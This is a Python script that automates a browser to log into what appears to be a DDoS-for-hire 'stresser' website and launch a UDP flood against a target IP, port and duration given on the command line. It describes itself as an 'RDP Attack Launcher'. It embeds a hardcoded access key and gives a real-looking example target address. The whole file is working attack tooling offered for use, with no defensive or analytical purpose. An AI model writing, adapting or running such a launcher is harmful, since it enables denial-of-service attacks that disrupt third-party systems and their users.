#!/usr/bin/env python3
"""
RDP Attack Launcher – retrostress.net (real Edge browser)
No hardcoded 'SYN' text – uses generic method dropdown selector.
Usage: python bg.py <IP> <PORT> <DURATION>
Example: python bg.py 20.235.92.205 12544 60
"""

import sys
import time
from playwright.sync_api import sync_playwright

BASE_URL = "https://retrostress.net"
ACCESS_KEY = "c858971a2d3c44168b58a3e959d0266c2c3698b3906e4dc1af780da3d4550f24"

def main():
    if len(sys.argv) != 4:
        print("Usage: python bg.py <IP> <PORT> <DURATION>")
        sys.exit(1)

    target_ip = sys.argv[1]
    target_port = sys.argv[2]
    duration = sys.argv[3]

    print(f"[+] Target: {target_ip}:{target_port} for {duration}s")
    print("[+] Launching Microsoft Edge...")

    with sync_playwright() as p:
        browser = p.chromium.launch(
            channel="msedge",
            headless=False,
            args=["--no-sandbox", "--disable-dev-shm-usage"]
        )
        context = browser.new_context(viewport={"width": 1366, "height": 768})
        page = context.new_page()

        # ---------- LOGIN ----------
        print("[+] Logging in...")
        page.goto(f"{BASE_URL}/auth")
        time.sleep(1.5)
        page.fill("#accessKey", ACCESS_KEY)
        page.click("#loginSubmitBtn")
        page.wait_for_load_state("networkidle", timeout=15000)
        print("   ✓ Login successful")

        # Go to panel
        print("[+] Navigating to panel...")
        page.goto(f"{BASE_URL}/panel")
        page.wait_for_selector("input[placeholder='127.0.0.1']", timeout=10000)
        print("   ✓ Panel loaded")

        # ---------- SELECT LAYER 4 ----------
        print("[+] Selecting LAYER 4")
        page.click("button:has-text('LAYER 4')")
        time.sleep(0.5)

        # ---------- SELECT UDP CATEGORY ----------
        print("[+] Selecting UDP category")
        page.click("button:has-text('UDP')")
        time.sleep(0.5)

        # ---------- SELECT UDP-BIG METHOD (without using 'SYN') ----------
        print("[+] Opening method dropdown...")
        # Find the dropdown element by its class or role (adjust if needed)
        # Option 1: any element that contains "TEST METHOD" then the dropdown button
        method_container = page.locator("div:has-text('TEST METHOD')").first
        if method_container.count():
            # Inside that container, find the clickable element (could be a button or div)
            dropdown = method_container.locator("button, div[role='button']").first
            dropdown.click()
        else:
            # Fallback: find any button or div that is likely the method selector
            # Look for the element that displays the current method (e.g., "SYN" but we don't hardcode)
            # Instead, find a clickable element inside the method row
            page.locator(".method-selector, .method-dropdown, [class*='method']").first.click()
        time.sleep(1)

        # Now type into the search input
        print("[+] Typing 'UDP-BIG' in search...")
        search_input = page.locator("input[placeholder*='Search methods']").first
        search_input.fill("UDP-BIG")
        time.sleep(1)

        # Press Enter to select the first match
        search_input.press("Enter")
        time.sleep(1)

        # Verify the method changed (look for any text indicating method is set)
        print("   ✓ Method selection attempt completed")

        # ---------- FILL IP, PORT, DURATION ----------
        print("[+] Filling target IP, port, and duration...")
        ip_input = page.locator("input[placeholder='127.0.0.1']")
        ip_input.fill(target_ip)
        time.sleep(0.3)

        port_input = page.locator("input[type='number']").first
        port_input.fill(target_port)
        time.sleep(0.3)

        # Duration is the second number input
        dur_inputs = page.locator("input[type='number']")
        if dur_inputs.count() >= 2:
            dur_inputs.nth(1).fill(duration)
        else:
            page.fill("input[placeholder*='duration']", duration)
        time.sleep(0.3)

        # ---------- SET CONCURRENTS TO 1 ----------
        print("[+] Setting concurrents to 1")
        # The button may show "1" or "1x"
        concurrent_btn = page.locator("button:has-text('1')").first
        if not concurrent_btn.count():
            concurrent_btn = page.locator("button:has-text('1x')").first
        concurrent_btn.click()
        time.sleep(0.3)

        # ---------- CLICK EXECUTE_TEST (Reliable) ----------
        print("[+] Waiting for EXECUTE_TEST to be enabled...")
        execute_btn = page.locator("button:has-text('EXECUTE_TEST')").first

        # Wait up to 15 seconds for button to be enabled (no 'disabled' attribute)
        for attempt in range(30):
            if execute_btn.is_visible():
                disabled = execute_btn.get_attribute("disabled")
                if not disabled:
                    print("   ✓ Execute button enabled")
                    break
            time.sleep(0.5)
        else:
            print("   ⚠ Timeout: button still disabled, forcing click via JavaScript")

        print("[+] Launching attack...")
        # Try normal click, fallback to JavaScript click
        try:
            execute_btn.click(timeout=5000)
        except:
            execute_btn.evaluate("el => el.click()")
        print("   ✓ Attack clicked!")

        print(f"\n✅ Attack sent to {target_ip}:{target_port} for {duration}s")
        print("   Browser will close in 10 seconds...")
        time.sleep(10)
        browser.close()

if __name__ == "__main__":
    main()